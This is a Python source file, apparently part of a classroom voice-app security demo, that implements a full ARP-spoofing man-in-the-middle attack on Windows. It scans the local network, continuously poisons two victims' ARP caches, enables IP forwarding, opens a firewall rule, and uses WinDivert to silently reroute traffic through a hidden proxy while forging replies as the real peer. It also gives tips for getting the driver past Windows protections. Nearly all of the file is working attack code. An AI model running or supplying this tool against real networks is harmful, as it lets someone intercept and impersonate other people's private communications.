# arp_mitm.py
# How Laptop C actually GETS into the middle - without Laptop A ever being told
# about C.
#
# The problem with the old demo:
#   A was configured to send straight to C's IP. That is not an attack, it is
#   cooperation. A real attacker is never handed the connection.
#
# The real technique (this file):
#   1. ARP SPOOFING  -> C lies at Layer 2: it tells A "B's IP is at MY MAC address"
#      (and tells B "A's IP is at MY MAC"). Both victims now send their traffic to
#      C by mistake. A still thinks it is talking to B's real IP.
#   2. TRANSPARENT REDIRECT (WinDivert) -> the hijacked packets arrive at C still
#      addressed to B. WinDivert rewrites them to a local proxy port, and rewrites
#      the proxy's replies so that - to A - they look like they came from B.
#      The proxy (mitm_core.MitmProxy) then relays everything on to the REAL B.
#
#   Result:   A  --(thinks it is talking to B)-->  C  -->  real B
#   and A/B are never reconfigured.
#
# Requires: scapy + pydivert + Npcap, and C must run as Administrator.
#
# NOTE ON WI-FI: ARP spoofing is a Layer-2 trick. Over some phone hotspots it is
# blocked (client isolation) or the Wi-Fi driver refuses to inject frames. Use
# preflight_check() BEFORE a live demo to find out, and fall back to the localhost
# lab mode if it fails. This is a limitation of the network, not of the code.

import socket
import subprocess
import threading
import time

import config


# ---- Windows Firewall helper -----------------------------------------------
# When WinDivert re-injects A's hijacked packet addressed to our proxy port, it
# still passes through the Windows Firewall before reaching our listening socket.
# The default inbound policy can silently DROP it, which looks exactly like "A
# timed out". We add a temporary allow-rule for the proxy port while attacking,
# and delete it on teardown. Best-effort: never fatal if netsh is unavailable.
_FIREWALL_RULE_NAME = "SecureVoiceMITMProxy"


def open_firewall(port, on_log=print):
    try:
        subprocess.run(
            ["netsh", "advfirewall", "firewall", "add", "rule",
             "name=" + _FIREWALL_RULE_NAME, "dir=in", "action=allow",
             "protocol=TCP", "localport=" + str(port)],
            capture_output=True, text=True, check=False,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
        on_log("Opened Windows Firewall for proxy port " + str(port)
               + " (so A's redirected packets can reach the proxy).")
    except Exception as error:
        on_log("Could not add firewall rule (continuing anyway): " + str(error))


def close_firewall(on_log=print):
    try:
        subprocess.run(
            ["netsh", "advfirewall", "firewall", "delete", "rule",
             "name=" + _FIREWALL_RULE_NAME],
            capture_output=True, text=True, check=False,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    except Exception:
        pass


# ---- WinDivert open-failure help -------------------------------------------
# When WinDivert.open() fails we are almost always elevated already (the ARP
# spoof, IP-forwarding and firewall steps all needed Administrator and ran). So
# "are you Administrator?" is the wrong advice. The real blocker is the WinDivert
# KERNEL DRIVER being refused, and WinError 5 (Access is denied) on a modern
# Windows 11 has three common, fixable causes - spell them out.
def windivert_open_help(error):
    msg = "WinDivert could not start: " + str(error)
    if "5" in str(getattr(error, "winerror", "")) or "Access is denied" in str(error):
        msg += ("\n    You ARE Administrator (ARP spoof + IP forwarding already ran), so"
                "\n    this is the WinDivert driver being blocked, not a rights problem. Fix:"
                "\n      1. Clear a stale WinDivert service - in an Admin PowerShell run:"
                "\n           sc.exe stop WinDivert ; sc.exe delete WinDivert"
                "\n         (ignore 'service does not exist'), then press Start again."
                "\n      2. Turn OFF Core Isolation > Memory Integrity (Windows Security >"
                "\n         Device security), then reboot - HVCI blocks WinDivert's driver."
                "\n      3. Close any other copy of this app / any VPN or firewall tool that"
                "\n         also uses WinDivert - only one program can hold the driver.")
    else:
        msg += "   (is WinDivert/Npcap installed? is any other copy already running?)"
    return msg


# ---- IP forwarding helper --------------------------------------------------
# THE crucial step for a real ARP-spoof MITM on Windows.
#
# When A's traffic is diverted to C by ARP spoofing, the frame arrives at C's NIC
# (L2 dst = C's MAC) but the IP destination is still B. By default Windows is NOT
# a router: a packet whose destination IP is not C's own is simply DROPPED, before
# our WinDivert redirect can act on it. That looks exactly like "A timed out" and
# no ">> ...ARRIVED at C" line ever prints.
#
# Enabling IP forwarding makes Windows process transit packets, so the diverted
# A->B packet travels up through the stack where WinDivert can catch and redirect
# it to our proxy. We turn it on when the attack starts and off on teardown.
#
# Set-NetIPInterface -Forwarding Enabled takes effect immediately (no reboot),
# unlike the IPEnableRouter registry switch. Best-effort: never fatal.

def _run_powershell(script):
    return subprocess.run(
        ["powershell", "-NoProfile", "-NonInteractive", "-Command", script],
        capture_output=True, text=True, check=False,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))


def enable_ip_forwarding(on_log=print):
    """Turn C into a router so diverted transit packets are not dropped.

    Returns True if forwarding is enabled on at least one interface.
    """
    try:
        # Enable on every connected interface; the diverted traffic may arrive on
        # Wi-Fi or Ethernet and we don't know which index in advance.
        result = _run_powershell(
            "Set-NetIPInterface -AddressFamily IPv4 -Forwarding Enabled "
            "-ErrorAction SilentlyContinue; "
            "(Get-NetIPInterface -AddressFamily IPv4 "
            "| Where-Object Forwarding -eq 'Enabled' | Measure-Object).Count")
        count = (result.stdout or "").strip().splitlines()
        enabled = bool(count and count[-1].strip() not in ("", "0"))
        if enabled:
            on_log("IP forwarding ENABLED on this laptop - diverted A->B packets "
                   "will now be processed (not dropped) so the proxy can catch them.")
        else:
            on_log("WARNING: could not confirm IP forwarding is on. Without it, "
                   "Windows drops the hijacked A->B packet and A will time out.")
        return enabled
    except Exception as error:
        on_log("Could not enable IP forwarding (continuing anyway): " + str(error))
        return False


def disable_ip_forwarding(on_log=print):
    """Restore the normal (non-routing) state when the attack stops."""
    try:
        _run_powershell(
            "Set-NetIPInterface -AddressFamily IPv4 -Forwarding Disabled "
            "-ErrorAction SilentlyContinue")
        on_log("IP forwarding disabled - laptop restored to normal.")
    except Exception:
        pass

# ---- optional heavy dependencies -------------------------------------------
# We import these lazily/safely so the GUI can still open (and run localhost mode)
# even if scapy / pydivert / Npcap are not installed.
try:
    from scapy.all import ARP, Ether, srp, send, sendp, getmacbyip, conf
    conf.verb = 0
    SCAPY_OK = True
    SCAPY_ERROR = ""
except Exception as _error:                       # pragma: no cover - env dependent
    SCAPY_OK = False
    SCAPY_ERROR = str(_error)

try:
    import pydivert
    PYDIVERT_OK = True
    PYDIVERT_ERROR = ""
except Exception as _error:                       # pragma: no cover - env dependent
    PYDIVERT_OK = False
    PYDIVERT_ERROR = str(_error)


PROXY_PORT = 13337          # local port C's hidden proxy listens on


# ---- small helpers ----------------------------------------------------------

def get_my_ip():
    """This laptop's IP on the current network (same trick as app.py)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except OSError:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip


def is_admin():
    """True if we are running with Administrator rights (needed for raw packets)."""
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def requirements_report():
    """A human-readable list of what is missing, or '' if everything is ready."""
    problems = []
    if not SCAPY_OK:
        problems.append("scapy is not available (" + SCAPY_ERROR + ") - run: pip install scapy, and install Npcap")
    if not PYDIVERT_OK:
        problems.append("pydivert is not available (" + PYDIVERT_ERROR + ") - run: pip install pydivert")
    if not is_admin():
        problems.append("not running as Administrator - raw packets need admin rights")
    return "\n".join(problems)


def scan_network(on_host=None, timeout=3):
    """ARP-scan the local /24 and return a list of {'ip','mac'} dicts.

    on_host(host) is called for each host as it is found (handy for a live GUI list).
    """
    if not SCAPY_OK:
        raise RuntimeError("scapy is required for scanning: " + SCAPY_ERROR)

    my_ip = get_my_ip()
    network = my_ip.rsplit(".", 1)[0] + ".0/24"
    answered, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network),
                      timeout=timeout, verbose=0)

    hosts = []
    for _, reply in answered:
        host = {"ip": reply.psrc, "mac": reply.hwsrc}
        if host["ip"] == my_ip:
            continue                               # skip ourselves
        hosts.append(host)
        if on_host:
            on_host(host)
    return hosts


def resolve_mac(ip, tries=3):
    """Find the MAC for an IP. Returns None if the host does not answer.

    If this returns None for A or B, client-to-client traffic is blocked on this
    network (classic phone-hotspot isolation) and ARP spoofing will NOT work here.
    """
    if not SCAPY_OK:
        raise RuntimeError("scapy is required: " + SCAPY_ERROR)
    for _ in range(tries):
        mac = getmacbyip(ip)
        if mac:
            return mac
        time.sleep(0.3)
    return None


def preflight_check(ip_a, ip_b):
    """Quick 'will the attack work on this network?' test, safe to run anytime.

    Returns (ok: bool, message: str). It only resolves the victims' MAC addresses;
    if both answer, Layer-2 client-to-client traffic is allowed and ARP spoofing
    will almost certainly work.
    """
    report = requirements_report()
    if report and (not SCAPY_OK):
        return False, report
    try:
        mac_a = resolve_mac(ip_a)
        mac_b = resolve_mac(ip_b)
    except Exception as error:
        return False, "Scan failed: " + str(error)

    if not mac_a and not mac_b:
        return False, ("Neither A nor B answered ARP. Either they are offline, or this\n"
                       "hotspot isolates clients (common on phone hotspots). ARP spoofing\n"
                       "cannot work here - use the Localhost lab mode for the demo.")
    if not mac_a:
        return False, "A (" + ip_a + ") did not answer ARP - offline or isolated by the hotspot."
    if not mac_b:
        return False, "B (" + ip_b + ") did not answer ARP - offline or isolated by the hotspot."

    extra = ""
    if report:
        extra = "\n\nStill to fix before the live attack:\n" + report
    return True, ("Both victims reachable at Layer 2:\n  A " + ip_a + " = " + mac_a
                  + "\n  B " + ip_b + " = " + mac_b
                  + "\nARP spoofing should work on this network." + extra)


# ---- ARP spoofer ------------------------------------------------------------

class ArpSpoofer:
    """Continuously poisons A's and B's ARP caches so their traffic flows to C."""

    def __init__(self, ip_a, ip_b, on_log=print, interval=2.0):
        self.ip_a = ip_a
        self.ip_b = ip_b
        self.on_log = on_log
        self.interval = interval
        self.mac_a = None
        self.mac_b = None
        self._stop = threading.Event()
        self._thread = None

    def _poison_once(self):
        # op=2 is an ARP "reply" (unsolicited = gratuitous ARP).
        # Send a proper Layer-2 frame addressed straight to each victim's MAC
        # (sendp + Ether(dst=...)), not a bare L3 send - otherwise scapy warns and
        # Windows may not deliver the poison to the right host at all.
        # Tell A: "B's IP (psrc) is at our MAC" (hwsrc defaults to our real MAC).
        sendp(Ether(dst=self.mac_a) / ARP(op=2, pdst=self.ip_a, hwdst=self.mac_a,
                                          psrc=self.ip_b), verbose=0)
        # Tell B: "A's IP is at our MAC".
        sendp(Ether(dst=self.mac_b) / ARP(op=2, pdst=self.ip_b, hwdst=self.mac_b,
                                          psrc=self.ip_a), verbose=0)

    def _loop(self):
        while not self._stop.is_set():
            try:
                self._poison_once()
            except Exception as error:
                self.on_log("ARP poison error: " + str(error))
            self._stop.wait(self.interval)

    def start(self):
        if not SCAPY_OK:
            raise RuntimeError("scapy is required for ARP spoofing: " + SCAPY_ERROR)
        self.mac_a = resolve_mac(self.ip_a)
        self.mac_b = resolve_mac(self.ip_b)
        if not self.mac_a or not self.mac_b:
            raise RuntimeError(
                "Could not resolve both victims' MACs (A=" + str(self.mac_a)
                + ", B=" + str(self.mac_b) + "). They are offline or the hotspot "
                "isolates clients - ARP spoofing will not work here.")
        self.on_log("Poisoning ARP:  A " + self.ip_a + " (" + self.mac_a + ")  <->  B "
                    + self.ip_b + " (" + self.mac_b + ")   both now point at us")
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def restore(self):
        """Heal both caches by broadcasting the correct MACs a few times."""
        if not (SCAPY_OK and self.mac_a and self.mac_b):
            return
        try:
            for _ in range(5):
                sendp(Ether(dst=self.mac_a) / ARP(op=2, pdst=self.ip_a, hwdst=self.mac_a,
                                                  psrc=self.ip_b, hwsrc=self.mac_b), verbose=0)
                sendp(Ether(dst=self.mac_b) / ARP(op=2, pdst=self.ip_b, hwdst=self.mac_b,
                                                  psrc=self.ip_a, hwsrc=self.mac_a), verbose=0)
                time.sleep(0.2)
            self.on_log("Restored A's and B's ARP caches to normal.")
        except Exception as error:
            self.on_log("Could not fully restore ARP caches: " + str(error))

    def stop(self):
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=3)
            self._thread = None
        self.restore()


# ---- WinDivert transparent redirect ----------------------------------------

class TransparentRedirect:
    """Rewrites hijacked traffic so C's local proxy can handle it invisibly.

    TWO WinDivert handles are needed because the two directions live on DIFFERENT
    WinDivert layers:

      * A -> B:PORT is a FORWARDED packet - it is addressed to B's IP, not ours, so
        it only appears on the NETWORK_FORWARD layer (the "just passing through"
        channel). A single NETWORK-layer handle - the old bug - never saw it, so IP
        forwarding quietly relayed A's message to B and the proxy caught nothing.
        We rewrite it to C:PROXY_PORT so Windows delivers it to our local proxy.

      * The proxy's reply C:PROXY_PORT -> A is a LOCAL outbound packet (it comes
        from our own socket), so it appears on the normal NETWORK layer. We rewrite
        its source to B:PORT so A believes the reply came from B.

    The proxy's own onward connection to the real B is not matched by either
    filter, so it passes through untouched.
    """

    def __init__(self, c_ip, b_ip, victim_port=None, proxy_port=PROXY_PORT, on_log=print):
        self.c_ip = c_ip
        self.b_ip = b_ip
        self.victim_port = victim_port if victim_port is not None else config.PORT
        self.proxy_port = proxy_port
        self.on_log = on_log
        self._fwd_divert = None       # NETWORK_FORWARD handle: catches A->B
        self._inject = None           # NETWORK handle: send-only, delivers to proxy
        self._net_divert = None       # NETWORK handle: catches our reply to A
        self._threads = []
        self._stop = False

    # Hijacked A->B transit packets. No inbound/outbound keyword here: on the
    # forward layer the packet is neither to nor from us, the filter alone narrows
    # it to exactly the A->B voice connection.
    def _fwd_filter(self):
        return ("tcp and ip.DstAddr == " + self.b_ip
                + " and tcp.DstPort == " + str(self.victim_port))

    # Our proxy's replies back to A: normal local outbound packets.
    def _net_filter(self):
        return ("outbound and tcp and ip.SrcAddr == " + self.c_ip
                + " and tcp.SrcPort == " + str(self.proxy_port))

    def _forward_loop(self):
        try:
            self._fwd_divert = pydivert.WinDivert(
                self._fwd_filter(), layer=pydivert.Layer.NETWORK_FORWARD)
            self._fwd_divert.open()
            # Send-only NETWORK handle. We re-inject the hijacked packet through
            # this one as a LOCAL inbound packet (see the loop below). Filter
            # "false" matches nothing, so it never steals real traffic.
            self._inject = pydivert.WinDivert("false")
            self._inject.open()
        except Exception as error:
            self.on_log("(forward) " + windivert_open_help(error))
            return

        self.on_log("WinDivert redirect active:  A->B:" + str(self.victim_port)
                    + "  =>  local proxy :" + str(self.proxy_port))
        in_count = 0          # hijacked A->B packets that actually reached us
        try:
            for packet in self._fwd_divert:
                if self._stop:
                    break
                in_count += 1
                if in_count == 1:
                    self.on_log("    >> First hijacked A->B packet ARRIVED at C "
                                "- the ARP spoof is working, redirecting to proxy.")
                packet.dst_addr = self.c_ip
                packet.dst_port = self.proxy_port
                # The packet is now addressed to US. Re-inject it as a LOCAL
                # inbound NETWORK packet so Windows delivers it to the proxy
                # socket. Sending it back on the forward handle instead would make
                # Windows try to forward it to itself and silently drop it - that
                # was why "ARRIVED at C" printed but the proxy saw nothing.
                packet.wd_addr.Layer = int(pydivert.Layer.NETWORK)
                packet.direction = pydivert.Direction.INBOUND
                # pydivert recalculates the IP/TCP checksums on send() for us.
                self._inject.send(packet)
        except Exception as error:
            if not self._stop:
                self.on_log("WinDivert forward loop ended: " + str(error))

    def _network_loop(self):
        try:
            self._net_divert = pydivert.WinDivert(self._net_filter())
            self._net_divert.open()
        except Exception as error:
            self.on_log("(reply) " + windivert_open_help(error))
            return

        out_count = 0         # proxy replies we disguised as coming from B
        try:
            for packet in self._net_divert:
                if self._stop:
                    break
                out_count += 1
                if out_count == 1:
                    self.on_log("    << First proxy reply sent back to A disguised as B.")
                packet.src_addr = self.b_ip
                packet.src_port = self.victim_port
                self._net_divert.send(packet)
        except Exception as error:
            if not self._stop:
                self.on_log("WinDivert reply loop ended: " + str(error))

    def start(self):
        if not PYDIVERT_OK:
            raise RuntimeError("pydivert is required for the redirect: " + PYDIVERT_ERROR)
        # Must come BEFORE the redirect: without IP forwarding, Windows drops the
        # diverted A->B transit packet before it even reaches the forward layer.
        enable_ip_forwarding(self.on_log)
        open_firewall(self.proxy_port, self.on_log)
        self._stop = False
        self._threads = [
            threading.Thread(target=self._forward_loop, daemon=True),
            threading.Thread(target=self._network_loop, daemon=True),
        ]
        for thread in self._threads:
            thread.start()

    def stop(self):
        self._stop = True
        for divert in (self._fwd_divert, self._inject, self._net_divert):
            if divert is not None:
                try:
                    divert.close()
                except Exception:
                    pass
        self._fwd_divert = None
        self._inject = None
        self._net_divert = None
        close_firewall(self.on_log)
        disable_ip_forwarding(self.on_log)
        for thread in self._threads:
            thread.join(timeout=3)
        self._threads = []
